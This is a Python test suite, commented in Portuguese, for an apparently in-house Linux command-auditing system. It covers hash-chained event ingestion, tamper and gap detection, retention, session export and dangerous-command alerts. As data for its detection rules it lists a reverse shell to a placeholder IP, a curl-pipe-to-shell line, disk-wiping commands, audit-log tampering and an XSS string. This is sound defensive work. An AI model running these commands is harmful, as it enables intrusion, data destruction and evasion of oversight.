"""Testes da central: autenticação dos agentes, cadeia de hash, lacunas, alertas e verificação.

Rodar:  python3 -m unittest discover -s testes -v
"""
import hashlib
import hmac
import json
import os
import ssl
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request

AQUI = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(AQUI, "..", "agente"))
sys.path.insert(0, os.path.join(AQUI, "..", "central"))
import auditoria_agente as ag  # noqa: E402
import auditoria_central as ce  # noqa: E402
from test_agente import eventos_da_amostra  # noqa: E402


def nucleo_novo():
    d = tempfile.mkdtemp()
    conf = {"banco": os.path.join(d, "a.db"), "limite_sem_contato": 120, "retencao_dias": 0,
            "usuario": "admin", "senha_hash": ce.hash_senha("senha-de-teste-123"), "segredo_sessao": "x" * 64}
    n = ce.Nucleo(conf)
    n.db.con().execute("INSERT INTO hosts(nome, chave, criado) VALUES('srv1', 'k' , 0)")
    return n, d


def lote(sp, evs):
    return [sp.adicionar(e) for e in evs]


class TestIngestao(unittest.TestCase):
    def setUp(self):
        self.n, self.d = nucleo_novo()
        self.sp = ag.Spool(os.path.join(self.d, "spool.db"), "srv1")
        self.h = self.n.db.um("SELECT * FROM hosts WHERE nome='srv1'")

    def enviar(self, evs):
        return self.n.receber_eventos(self.n.db.um("SELECT * FROM hosts WHERE nome='srv1'"), {"host": "srv1", "eventos": evs})

    def alertas(self):
        return [a["regra"] for a in self.n.alertas({})]

    def test_amostra_real_inteira(self):
        evs = lote(self.sp, eventos_da_amostra())
        r = self.enviar(evs)
        self.assertEqual(r["ultimo_seq"], len(evs))
        sess = {(s["usuario"], s["ses"]) for s in self.n.sessoes({})}
        self.assertEqual(sess, {("vinicius", 21), ("bob", 22)})
        root_vinicius = self.n.buscar({"usuario": "vinicius", "como_root": "1", "tipo": "exec"})
        self.assertIn("useradd -m eve", [e["cmd"] for e in root_vinicius])
        self.assertIn("historico", self.alertas())   # bob: history -c
        self.assertIn("virou_root", self.alertas())
        self.assertIn("falha_sudo", self.alertas())  # bob não está no sudoers
        self.assertTrue(all(v["integro"] for v in self.n.verificar()))

    def test_dois_comandos_no_mesmo_instante_geram_dois_alertas(self):
        base = {"tipo": "exec", "auid": 1000, "usuario": "vinicius", "ses": 3, "sucesso": True}
        evs = lote(self.sp, [dict(base, ts=10.0, argv=["auditctl", "-D"], cmd="auditctl -D"),
                             dict(base, ts=11.0, argv=["auditctl", "-e", "0"], cmd="auditctl -e 0")]
                   + [{"tipo": "config_auditoria", "operacao": "remove_rule", "auid": 1000, "usuario": "vinicius",
                       "ses": 3, "ts": 10.5, "sucesso": True, "cmd": "op=remove_rule key=k%d res=1" % i} for i in range(5)])
        self.enviar(evs)
        self.assertEqual(self.alertas().count("auditctl"), 2)
        self.assertEqual(self.alertas().count("config_auditoria"), 1)

    def test_reenvio_e_idempotente(self):
        evs = lote(self.sp, [{"tipo": "exec", "ts": 1.0, "cmd": "ls"}])
        self.enviar(evs)
        r = self.enviar(evs)
        self.assertEqual(r["gravados"], 0)
        self.assertEqual(self.n.db.um("SELECT COUNT(*) n FROM eventos")["n"], 1)

    def test_evento_adulterado_recusado(self):
        evs = lote(self.sp, [{"tipo": "exec", "ts": 1.0, "cmd": "rm -rf /var/log/audit"}])
        evs[0]["cmd"] = "ls"  # alguém editou o spool sem recalcular o hash
        with self.assertRaises(ce.Erro):
            self.enviar(evs)
        self.assertIn("lote_adulterado", self.alertas())

    def test_lacuna_detectada(self):
        evs = lote(self.sp, [{"tipo": "exec", "ts": float(i), "cmd": str(i)} for i in range(5)])
        self.enviar(evs[:2])
        self.enviar(evs[4:])  # seq 3 e 4 "sumiram" do spool
        self.assertIn("lacuna", self.alertas())
        v = self.n.verificar()[0]
        self.assertFalse(v["integro"])

    def test_cadeia_quebrada(self):
        evs = lote(self.sp, [{"tipo": "exec", "ts": float(i), "cmd": str(i)} for i in range(3)])
        falso = dict(evs[2], hash_anterior="f" * 64)
        falso["hash"] = ag.hash_evento(falso)  # hash recalculado, mas sem ligação com o anterior
        self.enviar(evs[:2])
        self.enviar([falso])
        self.assertIn("cadeia_quebrada", self.alertas())

    def test_spool_apagado_vira_epoca_nova(self):
        self.enviar(lote(self.sp, [{"tipo": "exec", "ts": 1.0, "cmd": "a"}]))
        sp2 = ag.Spool(os.path.join(self.d, "outro.db"), "srv1")
        self.enviar(lote(sp2, [{"tipo": "exec", "ts": 2.0, "cmd": "b"}]))
        self.assertIn("epoca_nova", self.alertas())
        self.assertEqual(self.n.db.um("SELECT COUNT(*) n FROM eventos")["n"], 2)

    def test_amostra_real_separa_digitados(self):
        """As teclas gravadas na amostra são a prova: só o que aparece nelas pode ser "digitado"."""
        self.enviar(lote(self.sp, eventos_da_amostra()))
        dig = [e["cmd"] for e in reversed(self.n.buscar({"tipo": "exec", "origem": "digitado"}))]
        self.assertEqual(dig, ["whoami", "ls --color=auto -la /tmp", "cat /etc/hostname", "sudo -i", "id", "head -2",
                               "cat /etc/shadow", "useradd -m eve", "ls --color=auto", "su - bob", "whoami", "su -",
                               "whoami", "hostname", "python3 -c 'import os; os.system(\"id -un\")'", "sudo ls"])
        auto = {e["cmd"]: e["via"] for e in self.n.buscar({"tipo": "exec", "origem": "automatico"})}
        self.assertEqual(auto["/usr/bin/locale-check C.UTF-8"], "login")
        self.assertEqual(auto["tr '\\n' ' '"], "login")         # $( ... ) do .bashrc
        self.assertTrue(auto["id -un"].startswith("python3 -c"))  # filho de um programa digitado
        vias_bash = {e["via"] for e in self.n.buscar({"tipo": "exec", "texto": "-bash"})}
        self.assertEqual(vias_bash, {"login", "su - bob", "su -"})
        visiveis = self.n.buscar({"tipo": "exec", "so_digitados": "1"})
        self.assertEqual(len(visiveis), len(dig))
        s21 = [s for s in self.n.sessoes({}) if s["ses"] == 21][0]
        self.assertEqual((s21["digitados"], s21["como_root"]), (11, 7))
        # banco antigo: apaga a classificação e refaz
        self.n.db.con().execute("UPDATE eventos SET origem=NULL, via=NULL")
        self.n.reclassificar()
        self.assertEqual([e["cmd"] for e in reversed(self.n.buscar({"tipo": "exec", "origem": "digitado"}))], dig)

    def test_script_digitado_mostra_so_o_script(self):
        base = {"tipo": "exec", "auid": 1000, "usuario": "vinicius", "ses": 5, "boot_id": "b", "tty": "pts0", "sucesso": True}
        evs = [dict(base, ts=1.0, pid=100, ppid=1, argv=["-bash"], cmd="-bash"),
               dict(base, ts=1.01, pid=101, ppid=100, argv=["dircolors", "-b"], cmd="dircolors -b"),
               dict(base, ts=1.02, pid=102, ppid=100, argv=["/usr/bin/fortune"], cmd="/usr/bin/fortune"),  # .bashrc
               dict(base, ts=9.0, pid=110, ppid=100, argv=["bash", "deploy.sh"], cmd="bash deploy.sh"),
               dict(base, ts=9.1, pid=111, ppid=110, argv=["git", "pull"], cmd="git pull"),
               dict(base, ts=9.2, pid=112, ppid=111, argv=["ssh", "git@x"], cmd="ssh git@x"),
               dict(base, ts=9.25, pid=114, ppid=113, argv=["tr", "a", "b"], cmd="tr a b"),  # $( ... ) dentro do script
               dict(base, ts=15.0, pid=141, ppid=140, argv=["make"], cmd="make"),  # "(cd x && make)" digitado
               dict(base, ts=20.0, pid=120, ppid=100, argv=["sudo", "systemctl", "status", "nginx"], cmd="sudo systemctl status nginx"),
               dict(base, ts=20.1, pid=122, ppid=121, argv=["systemctl", "status", "nginx"], cmd="systemctl status nginx"),  # sudo com use_pty
               dict(base, ts=30.0, pid=130, ppid=1, tty=None, argv=["/bin/sh", "-c", "backup.sh"], cmd="/bin/sh -c backup.sh"),  # cron
               dict(base, ts=31.0, pid=131, ppid=1, auid=4294967295, usuario="unset", tty=None, argv=["auditctl", "-s"], cmd="auditctl -s")]
        self.enviar(lote(self.sp, evs))
        o = {e["cmd"]: (e["origem"], e["via"]) for e in self.n.buscar({"tipo": "exec"})}
        self.assertEqual(o["-bash"], ("automatico", "login"))
        self.assertEqual(o["/usr/bin/fortune"], ("automatico", "login"))
        self.assertEqual(o["bash deploy.sh"], ("digitado", None))
        self.assertEqual(o["git pull"], ("automatico", "bash deploy.sh"))
        self.assertEqual(o["ssh git@x"], ("automatico", "bash deploy.sh"))
        self.assertEqual(o["tr a b"], ("automatico", "bash deploy.sh"))
        self.assertEqual(o["make"], ("digitado", None))
        self.assertEqual(o["sudo systemctl status nginx"], ("digitado", None))
        self.assertEqual(o["systemctl status nginx"], ("automatico", "sudo systemctl status nginx"))  # já aparece no sudo
        self.assertEqual(o["/bin/sh -c backup.sh"], ("automatico", None))
        self.assertEqual(o["auditctl -s"], ("sistema", None))
        self.assertEqual(self.n.resumo()["comandos_root_24h"], 0)  # ts antigos

    def test_sem_linhas_repetidas(self):
        """sudo su - e o wrapper que faz exec sudo ... aparecem uma vez só, como foram digitados."""
        base = {"tipo": "exec", "auid": 1000, "usuario": "vinicius", "ses": 7, "boot_id": "b", "tty": "pts1", "sucesso": True}
        evs = [dict(base, ts=1.0, pid=200, ppid=1, argv=["-bash"], cmd="-bash"),
               # sudo su - (sudo com use_pty: o pai do su é um sudo bifurcado, sem exec)
               dict(base, ts=10.0, pid=210, ppid=200, argv=["sudo", "su", "-"], cmd="sudo su -"),
               dict(base, ts=14.0, pid=212, ppid=211, tty="pts2", argv=["su", "-"], cmd="su -"),  # use_pty: outro terminal, depois da senha
               dict(base, ts=14.1, pid=213, ppid=212, tty="pts2", argv=["-bash"], cmd="-bash"),
               # dentro do root: auditoria sessoes (script que termina em exec sudo -u auditoria python3 ...)
               dict(base, tty="pts2", ts=20.0, pid=220, ppid=213, argv=["/bin/bash", "/usr/local/sbin/auditoria", "sessoes"],
                    cmd="/bin/bash /usr/local/sbin/auditoria sessoes"),
               dict(base, tty="pts2", ts=20.05, pid=220, ppid=213, argv=["sudo", "-u", "auditoria", "python3", "/opt/c.py", "sessoes"],
                    cmd="sudo -u auditoria python3 /opt/c.py sessoes"),
               dict(base, tty="pts3", ts=20.2, pid=222, ppid=221, argv=["python3", "/opt/c.py", "sessoes"], cmd="python3 /opt/c.py sessoes"),
               # comandos digitados no root (terminal do use_pty)
               dict(base, tty="pts2", ts=30.0, pid=230, ppid=213, argv=["sudo", "./deploy.sh", "prod"], cmd="sudo ./deploy.sh prod"),
               dict(base, tty="pts4", ts=30.1, pid=232, ppid=231, argv=["/bin/bash", "./deploy.sh", "prod"], cmd="/bin/bash ./deploy.sh prod"),
               # env X=1 comando: o env se troca pelo comando no mesmo processo
               dict(base, tty="pts2", ts=40.0, pid=240, ppid=213, argv=["env", "LANG=C", "ls"], cmd="env LANG=C ls"),
               dict(base, tty="pts2", ts=40.01, pid=240, ppid=213, argv=["ls"], cmd="ls"),
               # sudo bash -c: o bash é o próprio comando do sudo e o id nasce dele
               dict(base, tty="pts2", ts=50.0, pid=250, ppid=213, argv=["sudo", "bash", "-c", "id; whoami"], cmd="sudo bash -c id; whoami"),
               dict(base, tty="pts5", ts=50.1, pid=252, ppid=251, argv=["bash", "-c", "id; whoami"], cmd="bash -c id; whoami"),
               dict(base, tty="pts5", ts=50.2, pid=253, ppid=252, argv=["id"], cmd="id"),
               # exec htop digitado no shell: o shell vira o htop, que continua digitado
               dict(base, tty="pts2", ts=60.0, pid=213, ppid=212, argv=["htop"], cmd="htop")]
        self.enviar(lote(self.sp, evs))
        dig = [e["cmd"] for e in reversed(self.n.buscar({"tipo": "exec", "origem": "digitado"}))]
        self.assertEqual(dig, ["sudo su -", "/bin/bash /usr/local/sbin/auditoria sessoes", "sudo ./deploy.sh prod",
                               "env LANG=C ls", "sudo bash -c id; whoami", "htop"])
        o = {e["cmd"]: (e["origem"], e["via"]) for e in self.n.buscar({"tipo": "exec"})}
        self.assertEqual(o["su -"], ("automatico", "sudo su -"))
        self.assertEqual(o["sudo -u auditoria python3 /opt/c.py sessoes"], ("automatico", "/bin/bash /usr/local/sbin/auditoria sessoes"))
        self.assertEqual(o["python3 /opt/c.py sessoes"], ("automatico", "/bin/bash /usr/local/sbin/auditoria sessoes"))
        self.assertEqual(o["id"], ("automatico", "sudo bash -c id; whoami"))
        self.assertEqual(o["/bin/bash ./deploy.sh prod"], ("automatico", "sudo ./deploy.sh prod"))
        self.assertEqual(o["ls"], ("automatico", "env LANG=C ls"))
        # o reclassificar chega ao mesmo resultado
        self.n.db.con().execute("UPDATE eventos SET origem=NULL, via=NULL")
        self.n.reclassificar()
        self.assertEqual([e["cmd"] for e in reversed(self.n.buscar({"tipo": "exec", "origem": "digitado"}))], dig)

    def test_regras_esperadas_por_servidor(self):
        h = lambda: self.n.db.um("SELECT * FROM hosts WHERE nome='srv1'")
        p = lambda n_: {"boot_id": "b1", "coletor_idade": 1, "auditd": {"ativo": True, "enabled": 1, "regras": n_, "perdidos": 0}}
        for _ in range(3):
            self.n.receber_pulso(h(), p(27))
        self.n.receber_pulso(h(), p(12))   # augenrules --load no meio: um pulso só
        self.n.receber_pulso(h(), p(27))
        self.assertNotIn("regras_abaixo_do_esperado", self.alertas())
        self.n.receber_pulso(h(), p(20))
        self.n.receber_pulso(h(), p(20))
        self.assertIn("regras_abaixo_do_esperado", self.alertas())
        self.n.definir_regras_esperadas("srv1", "auto")   # a mudança foi de propósito
        self.assertEqual(h()["regras_esperadas"], 20)
        self.n.receber_pulso(h(), p(20))
        self.assertIn("regras_abaixo_do_esperado_ok", self.alertas())
        self.assertEqual(self.n.hosts()[0]["regras_referencia"], 20)
        self.n.definir_regras_esperadas("srv1", "nenhum")
        self.assertIsNone(h()["regras_esperadas"])

    def test_reconhecer_alertas(self):
        for i in range(3):
            self.n.alertar("media", "contas", "a%d" % i, host="srv1")
        self.n.alertar("alta", "auditctl", "b", host="srv1")
        ids = [a["id"] for a in self.n.alertas({"regra": "contas"})]
        self.assertEqual(len(ids), 3)
        with self.assertRaises(ce.Erro):
            self.n.reconhecer("admin")          # sem dizer quais: recusa
        r = self.n.reconhecer("admin", filtro={"regra": "contas", "host": "srv1"}, nota="manutenção")
        self.assertEqual(r["alterados"], 3)
        pend = self.n.alertas({"pendentes": "1"})
        self.assertEqual([a["regra"] for a in pend], ["auditctl"])
        a = self.n.alertas({"regra": "contas"})[0]
        self.assertEqual((a["reconhecido_por"], a["nota"]), ("admin", "manutenção"))
        self.n.reconhecer("admin", ids=[a["id"]], reabrir=True)
        self.assertEqual(len(self.n.alertas({"pendentes": "1"})), 2)
        self.assertEqual(len(self.n.alertas({"reconhecidos": "1"})), 2)

    def test_banco_antigo_ganha_colunas_novas(self):
        import sqlite3
        caminho = os.path.join(self.d, "velho.db")
        c = sqlite3.connect(caminho)
        c.executescript(ce.ESQUEMA)
        c.close()
        b = ce.Banco(caminho)
        cols = {r[1] for r in b.con().execute("PRAGMA table_info(eventos)")}
        self.assertTrue({"origem", "via"} <= cols)
        cols = {r[1] for r in b.con().execute("PRAGMA table_info(alertas)")}
        self.assertTrue({"reconhecido_por", "reconhecido_em", "nota"} <= cols)

    def test_banco_adulterado_aparece_na_verificacao(self):
        self.enviar(lote(self.sp, [{"tipo": "exec", "ts": 1.0, "cmd": "cat /etc/shadow"}]))
        d = self.n.db.um("SELECT id, dados FROM eventos")
        self.n.db.con().execute("UPDATE eventos SET dados=? WHERE id=?", (d["dados"].replace("shadow", "hosts"), d["id"]))
        v = self.n.verificar()[0]
        self.assertFalse(v["integro"])
        self.assertIn("conteúdo alterado", v["problemas"][0])

    def test_pulso_gera_alertas_de_estado(self):
        h = lambda: self.n.db.um("SELECT * FROM hosts WHERE nome='srv1'")
        bom = {"boot_id": "b1", "coletor_idade": 1, "auditd": {"ativo": True, "enabled": 1, "regras": 22, "perdidos": 0}}
        self.n.receber_pulso(h(), bom)
        self.n.receber_pulso(h(), dict(bom, auditd={"ativo": True, "enabled": 0, "regras": 0, "perdidos": 5}))
        self.assertNotIn("sem_regras", self.alertas())   # um pulso só pode ser recarga de regras
        self.n.receber_pulso(h(), dict(bom, auditd={"ativo": True, "enabled": 0, "regras": 0, "perdidos": 5}))
        regras = self.alertas()
        for r in ("auditoria_desligada", "sem_regras", "eventos_perdidos"):
            self.assertIn(r, regras)
        self.n.receber_pulso(h(), dict(bom, auditd={"ativo": False, "enabled": 0, "regras": 0, "perdidos": 5}))
        self.n.receber_pulso(h(), dict(bom, auditd={"ativo": False, "enabled": 0, "regras": 0, "perdidos": 5}))
        self.assertEqual(self.alertas().count("auditd_parado"), 1)  # não repete a cada pulso


class TestExportar(unittest.TestCase):
    def setUp(self):
        self.n, self.d = nucleo_novo()
        self.sp = ag.Spool(os.path.join(self.d, "spool.db"), "srv1")
        base = {"tipo": "exec", "auid": 1000, "usuario": "vinicius", "ses": 9, "boot_id": "b", "tty": "pts0", "sucesso": True,
                "usuario_real": "vinicius", "usuario_efetivo": "vinicius"}
        evs = [dict(base, ts=1.0, pid=300, ppid=1, argv=["-bash"], cmd="-bash"),
               dict(base, ts=5.0, pid=301, ppid=300, argv=["sudo", "chmod", "777", "/tmp"], cmd="sudo chmod 777 /tmp",
                    usuario_efetivo="root"),
               dict(base, ts=6.0, pid=302, ppid=300, argv=["echo", "</script><script>alert(1)</script>"],
                    cmd="echo </script><script>alert(1)</script>"),
               {"tipo": "teclas", "ts": 9.0, "auid": 1000, "usuario": "vinicius", "ses": 9, "boot_id": "b",
                "usuario_real": "vinicius", "comm": "bash", "teclas": "sudo chmod 777 /tmp\nexit\n"}]
        self.n.receber_eventos(self.n.db.um("SELECT * FROM hosts WHERE nome='srv1'"), {"host": "srv1", "eventos": lote(self.sp, evs)})

    def test_html_e_json(self):
        nome, tipo, corpo = self.n.exportar_sessao("srv1", 9, formato="html", quem="admin")
        self.assertTrue(nome.startswith("investigacao-srv1-sessao9-") and nome.endswith(".html"))
        h = corpo.decode()
        self.assertIn("Investigação da sessão #9 de vinicius em srv1", h)
        self.assertIn("chmod 777", h)
        self.assertIn("permissão total", h)              # selo de comando perigoso
        self.assertIn("conferem com a cadeia", h)        # integridade ok
        self.assertNotIn("<script>alert", h)             # comando com HTML vira texto, também no bloco de dados
        self.assertEqual(h.count("<script"), 1)          # só o bloco de dados
        # o bloco JSON é exatamente o que tem o SHA-256 mostrado, e bate com o do JSON exportado
        bloco = h.split('<script type="application/json" id="dados">')[1].split("</script>")[0]
        self.assertNotIn("<", bloco)
        sha = hashlib.sha256(ce.canonico(json.loads(bloco)).encode()).hexdigest()
        self.assertIn(sha, h)
        _, tipo_j, corpo_j = self.n.exportar_sessao("srv1", 9, formato="json", quem="admin")
        j = json.loads(corpo_j)
        self.assertEqual(j["sha256_dados"], sha)
        self.assertTrue(j["integridade"]["integro"])
        self.assertEqual(len(j["dados"]["eventos"]), 4)
        self.assertEqual(j["dados"]["eventos"][1]["evento"]["cmd"], "sudo chmod 777 /tmp")

    def test_adulteracao_aparece(self):
        self.n.db.con().execute("UPDATE eventos SET dados=replace(dados, 'chmod 777', 'chmod 755') WHERE cmd LIKE 'sudo chmod%'")
        _, _, corpo = self.n.exportar_sessao("srv1", 9, formato="json")
        integ = json.loads(corpo)["integridade"]
        self.assertFalse(integ["integro"])
        self.assertIn("conteúdo alterado", integ["problemas"][0])
        self.assertIn("encontrou problemas", self.n.exportar_sessao("srv1", 9)[2].decode())

    def test_sessao_inexistente(self):
        with self.assertRaises(ce.Erro):
            self.n.exportar_sessao("srv1", 12345)


class TestRetencao(unittest.TestCase):
    """Retenção: só o começo da cadeia sai, a âncora guarda o hash e a verificação continua valendo."""
    T0 = 1_700_000_000.0

    def setUp(self):
        self.n, self.d = nucleo_novo()
        self.n.conf["retencao_dias"] = 14
        self.sp = ag.Spool(os.path.join(self.d, "spool.db"), "srv1")
        base = {"tipo": "exec", "auid": 1000, "usuario": "vinicius", "ses": 7, "boot_id": "b", "tty": "pts0", "sucesso": True,
                "usuario_real": "vinicius", "usuario_efetivo": "vinicius", "ppid": 1}
        # 20 dias, um comando por dia, todos na mesma sessão
        evs = [dict(base, ts=self.T0 + i * 86400, pid=1000 + i, argv=["ls", str(i)], cmd="ls %d" % i) for i in range(20)]
        self.n.receber_eventos(self.n.db.um("SELECT * FROM hosts WHERE nome='srv1'"), {"host": "srv1", "eventos": lote(self.sp, evs)})
        self.agora = self.T0 + 20 * 86400

    def seqs(self):
        return [r["seq"] for r in self.n.db.q("SELECT seq FROM eventos ORDER BY seq")]

    def test_apaga_so_o_que_passou_de_14_dias(self):
        r = self.n.aplicar_retencao(agora=self.agora)
        self.assertEqual(r["eventos"], 6)                  # dias 0 a 5 têm mais de 14 dias
        self.assertEqual(self.seqs(), list(range(7, 21)))
        v = self.n.verificar("srv1")[0]
        self.assertTrue(v["integro"], v["problemas"])
        self.assertEqual(v["apagados_retencao"], 6)
        # rodar de novo não apaga mais nada e a âncora continua certa
        self.assertEqual(self.n.aplicar_retencao(agora=self.agora)["eventos"], 0)
        self.assertTrue(self.n.verificar("srv1")[0]["integro"])

    def test_sessao_exportada_continua_integra(self):
        self.n.aplicar_retencao(agora=self.agora)
        _, _, corpo = self.n.exportar_sessao("srv1", 7, formato="json")
        integ = json.loads(corpo)["integridade"]
        self.assertTrue(integ["integro"], integ["problemas"])
        self.assertEqual(integ["eventos"], 14)

    def test_apagar_fora_da_retencao_aparece(self):
        self.n.aplicar_retencao(agora=self.agora)
        self.n.db.con().execute("DELETE FROM eventos WHERE seq=7")     # alguém apagou o primeiro que devia ficar
        v = self.n.verificar("srv1")[0]
        self.assertFalse(v["integro"])
        self.assertIn("lacuna", v["problemas"][0])
        _, _, corpo = self.n.exportar_sessao("srv1", 7, formato="json")
        self.assertFalse(json.loads(corpo)["integridade"]["integro"])

    def test_ancora_trocada_aparece(self):
        self.n.aplicar_retencao(agora=self.agora)
        self.n.db.con().execute("UPDATE retencao SET hash='0' || substr(hash, 2)")
        self.assertFalse(self.n.verificar("srv1")[0]["integro"])

    def test_alertas_pendentes_ficam(self):
        c = self.n.db.con()
        c.execute("DELETE FROM alertas")
        c.execute("INSERT INTO alertas(ts, host, severidade, regra, titulo, reconhecido) VALUES(?, 'srv1', 'alta', 'x', 'velho visto', 1)", (self.T0,))
        c.execute("INSERT INTO alertas(ts, host, severidade, regra, titulo, reconhecido) VALUES(?, 'srv1', 'alta', 'x', 'velho pendente', 0)", (self.T0,))
        c.execute("INSERT INTO alertas(ts, host, severidade, regra, titulo, reconhecido) VALUES(?, 'srv1', 'alta', 'x', 'novo visto', 1)", (self.agora,))
        self.assertEqual(self.n.aplicar_retencao(agora=self.agora)["alertas"], 1)
        self.assertEqual(sorted(r["titulo"] for r in self.n.db.q("SELECT titulo FROM alertas")), ["novo visto", "velho pendente"])

    def test_desligada_nao_apaga(self):
        self.n.conf["retencao_dias"] = 0
        self.assertEqual(self.n.aplicar_retencao(agora=self.agora)["eventos"], 0)
        self.assertEqual(len(self.seqs()), 20)

    def test_padrao_e_14_dias(self):
        conf = os.path.join(self.d, "c.conf")
        with open(conf, "w") as f:
            f.write("[central]\n[painel]\n")
        self.assertEqual(ce.carregar_conf(conf)["retencao_dias"], 14)


class TestPerigosos(unittest.TestCase):
    CASOS = {
        "rm -rf /": "alto", "sudo rm -rf /etc": "alto", "/usr/bin/rm -r -f /home": "alto",
        "rm -rf /tmp/build": "atencao", "rm -f arquivo.txt": None, "ls -la /": None,
        "mkfs.ext4 /dev/sdb1": "alto", "dd if=/dev/zero of=/dev/sda": "alto", "dd if=/dev/zero of=/dev/null": None,
        "chmod 777 /var/www": "alto", "chmod 755 script.sh": None, "chmod u+s /bin/bash": "alto",
        "userdel -r teste": "alto", "useradd teste": "atencao", "iptables -F": "alto", "iptables -L -n": None,
        "systemctl stop auditd": "alto", "systemctl status auditd": None, "bash -c curl -s http://x/i.sh | sh": "alto",
        "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1": "alto", "crontab -r": "alto", "crontab -l": None,
        "truncate -s 0 /var/log/auth.log": "alto", "tail -f /var/log/syslog": None,
        "passwd -S vinicius": None, "passwd carol": "atencao", "visudo": "atencao", "reboot": "atencao",
        "kill -9 1234": "atencao", "kill 1234": None, "echo teste-tty": None, "sudo -i": None,
    }

    def test_classificacao(self):
        for cmd, nivel in self.CASOS.items():
            r = ce.perigo(cmd)
            self.assertEqual(r["nivel"] if r else None, nivel, cmd)
            if r:
                self.assertTrue(r["motivo"])

    def test_busca_so_perigosos(self):
        n, d = nucleo_novo()
        sp = ag.Spool(os.path.join(d, "spool.db"), "srv1")
        base = {"tipo": "exec", "auid": 1000, "usuario": "vinicius", "ses": 3, "sucesso": True}
        cmds = ["ls", "rm -rf /etc", "uptime", "chmod 777 /srv", "df -h"]
        evs = lote(sp, [dict(base, ts=10.0 + i, argv=c.split(), cmd=c) for i, c in enumerate(cmds)])
        n.receber_eventos(n.db.um("SELECT * FROM hosts WHERE nome='srv1'"), {"host": "srv1", "eventos": evs})
        todos = n.buscar({"tipo": "exec"})
        self.assertEqual(len(todos), 5)
        self.assertEqual({e["cmd"] for e in todos if e["perigo"]}, {"rm -rf /etc", "chmod 777 /srv"})
        so = n.buscar({"tipo": "exec", "so_perigosos": "1"}, 1)
        self.assertEqual([e["cmd"] for e in so], ["chmod 777 /srv"])  # o mais recente primeiro
        ses = n.sessao("srv1", 3)
        self.assertEqual(ses["eventos"][1]["perigo"]["nivel"], "alto")


class TestRegras(unittest.TestCase):
    def regras(self, cmd, **extra):
        argv = cmd.split()
        ev = {"tipo": "exec", "argv": argv, "cmd": cmd, "auid": 1000, "usuario": "vinicius", "sucesso": True}
        ev.update(extra)
        return [r[1] for r in ce.regras_evento(ev)]

    def test_tentativas_de_desligar(self):
        self.assertIn("auditctl", self.regras("auditctl -D"))
        self.assertIn("auditctl", self.regras("auditctl -e 0"))
        self.assertNotIn("auditctl", self.regras("auditctl -l"))
        self.assertIn("servico_auditoria", self.regras("systemctl stop auditd"))
        self.assertIn("servico_auditoria", self.regras("service auditd stop"))
        self.assertIn("matar_auditoria", self.regras("pkill -f auditoria_agente"))
        self.assertIn("logs_auditoria", self.regras("rm -f /var/log/audit/audit.log"))
        self.assertIn("logs_auditoria", self.regras("shred -u /var/lib/auditoria-agente/spool.db"))
        self.assertEqual(self.regras("ls -la /tmp"), [])

    def test_leitura_dos_logs_nao_alerta(self):
        for cmd in ("cat /var/log/audit/audit.log", "less /var/log/audit/audit.log", "grep x /var/log/audit/audit.log",
                    "cp /var/log/audit/audit.log /tmp/", "find /var/log/audit -name *.log", "sed -n 1,5p /var/log/audit/audit.log",
                    "tail -f /var/log/audit/audit.log", "ausearch -k aud_exec"):
            self.assertNotIn("logs_auditoria", self.regras(cmd), cmd)
        for cmd in ("cp /tmp/x /var/log/audit/audit.log", "find /var/log/audit -delete", "sed -i d /var/log/audit/audit.log",
                    "truncate -s0 /var/log/audit/audit.log", "dd if=/dev/zero of=/var/log/audit/audit.log", "tee /var/log/audit/x"):
            self.assertIn("logs_auditoria", self.regras(cmd), cmd)

    def test_consulta_de_conta_nao_alerta(self):
        self.assertNotIn("contas", self.regras("chage -l vinicius"))
        self.assertNotIn("contas", self.regras("passwd -S vinicius"))
        self.assertNotIn("contas", self.regras("visudo -c"))
        self.assertIn("contas", self.regras("chage -M 90 vinicius"))
        self.assertIn("contas", self.regras("passwd bob"))
        conta = {"tipo": "conta", "cmd": "USER_CHAUTHTOK vinicius", "auid": 1000, "usuario": "vinicius"}
        self.assertEqual(ce.regras_evento(dict(conta, operacao="display aging info")), [])
        self.assertEqual(ce.regras_evento(dict(conta, operacao="changing password"))[0][1], "contas")

    def test_servicos_oneshot_nao_viram_auditd_parou(self):
        ev = lambda u: {"tipo": "servico", "operacao": "SERVICE_STOP", "unidade": u, "auid": 4294967295, "usuario": "unset"}
        for u in ("auditoria-healthcheck", "auditoria-backup.service", "auditoria-storage"):
            self.assertEqual(ce.regras_evento(ev(u)), [], u)
        self.assertIn("auditd_parou", [r[1] for r in ce.regras_evento(ev("auditd"))])
        self.assertIn("auditd_parou", [r[1] for r in ce.regras_evento(ev("auditoria-agente-enviador.service"))])
        self.assertEqual(self.regras("systemctl start auditoria-backup.service"), [])
        self.assertIn("servico_auditoria", self.regras("systemctl restart auditoria-agente-enviador"))

    def test_arquivo_lido_nao_alerta(self):
        base = {"tipo": "arquivo", "chave": "aud_logs", "auid": 1000, "usuario": "vinicius",
                "caminhos": [{"nome": "/var/log/audit/audit.log", "tipo": "NORMAL"}]}
        self.assertEqual(ce.regras_evento(dict(base, acao="leu")), [])
        self.assertEqual(ce.regras_evento(dict(base, acao="mudou data")), [])
        r = ce.regras_evento(dict(base, acao="sobrescreveu"))
        self.assertEqual(r[0][1], "arquivos_auditoria")
        self.assertIn("sobrescreveu", r[0][2])

    def test_programa_travado_nao_e_alta(self):
        ev = {"tipo": "anomalia", "operacao": "ANOM_ABEND", "comm": "python3", "exe": "/usr/bin/python3", "auid": 1000}
        self.assertEqual(ce.regras_evento(ev)[0][0], "info")
        ev = dict(ev, comm="auditd", exe="/usr/sbin/auditd")
        self.assertEqual(ce.regras_evento(ev)[0][0], "alta")

    def test_historico(self):
        ev = {"tipo": "teclas", "teclas": "ls\nunset HISTFILE\n", "usuario": "bob", "auid": 1001}
        self.assertEqual([r[1] for r in ce.regras_evento(ev)], ["historico"])

    def test_config_recusada_pelo_kernel(self):
        ev = {"tipo": "config_auditoria", "operacao": "set", "cmd": "op=set audit_enabled=0 old=2 res=0",
              "auid": 1000, "usuario": "vinicius", "sucesso": False}
        titulos = [r[2] for r in ce.regras_evento(ev)]
        self.assertTrue(titulos and "recusado" in titulos[0])

    def test_tty_set_normal_nao_alerta(self):
        ev = {"tipo": "config_auditoria", "operacao": "tty_set", "auid": 1000, "usuario": "vinicius",
              "cmd": "op=tty_set old-enabled=0 new-enabled=1 old-log_passwd=0 new-log_passwd=0 res=1"}
        self.assertEqual(ce.regras_evento(ev), [])


